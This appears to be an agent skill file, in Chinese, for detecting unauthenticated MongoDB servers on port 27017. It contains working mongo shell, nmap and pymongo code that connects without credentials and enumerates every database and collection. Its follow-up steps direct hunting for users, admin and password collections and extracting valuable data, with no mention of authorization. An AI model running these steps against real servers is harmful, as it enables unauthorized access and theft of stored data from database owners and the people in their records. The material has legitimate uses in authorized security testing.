---
name: mongodb_unauth
description: 在nmap发现目标27017端口开放且服务为MongoDB后，检测未授权访问并枚举数据库和集合信息
---

# MongoDB 未授权访问检测

## 功能

检测MongoDB服务是否存在未授权访问，枚举数据库和敏感信息。

## 平台兼容性

| 平台 | 兼容性 | 工具 |
|------|--------|------|
| Linux | ✅ 原生支持 | mongo, nmap |
| Windows | ✅ 支持 | mongo(WSL), nmap |
| macOS | ✅ 原生支持 | mongo |

## 漏洞信息

- **默认端口**: 27017
- **未授权访问**: 默认安装无认证，可远程直接连接
- **信息泄露**: 可读取数据库、集合、敏感文档

## 前置条件

- 目标 27017 端口开放
- 服务识别为 MongoDB

## 使用步骤

### 步骤 1: MongoDB 客户端连接

```bash
# 直接连接，无密码
mongo {target_ip}:27017 --eval "db.adminCommand('listDatabases')"
mongo {target_ip}:27017 --eval "show dbs"
```

### 步骤 2: Nmap 脚本检测

```bash
nmap -p27017 --script mongodb-info,mongodb-databases {target_ip}
```

### 步骤 3: Python 检测

```python
from pymongo import MongoClient

try:
    client = MongoClient('{target_ip}', 27017, serverSelectionTimeoutMS=5000)
    dbs = client.list_database_names()
    print(f'未授权访问成功! 数据库: {dbs}')
    for db_name in dbs:
     db = client[db_name]
     collections = db.list_collection_names()
     print(f'{db_name}: {collections}')
    client.close()
except Exception as e:
    print(f'失败: {e}')
```

## 成功标志

- `mongo` 客户端成功返回数据库列表
- Python pymongo 成功连接并枚举出数据库
- Nmap 返回 MongoDB 版本和数据库信息

## 验证成功后动作

1. 枚举所有数据库和集合
2. 查找敏感表（users, admin, config, password）
3. 提取有价值的数据

## 关联 Skill

- `nmap_fast`: 发现27017端口
- `info_collect_basic`: 数据库信息收集整理
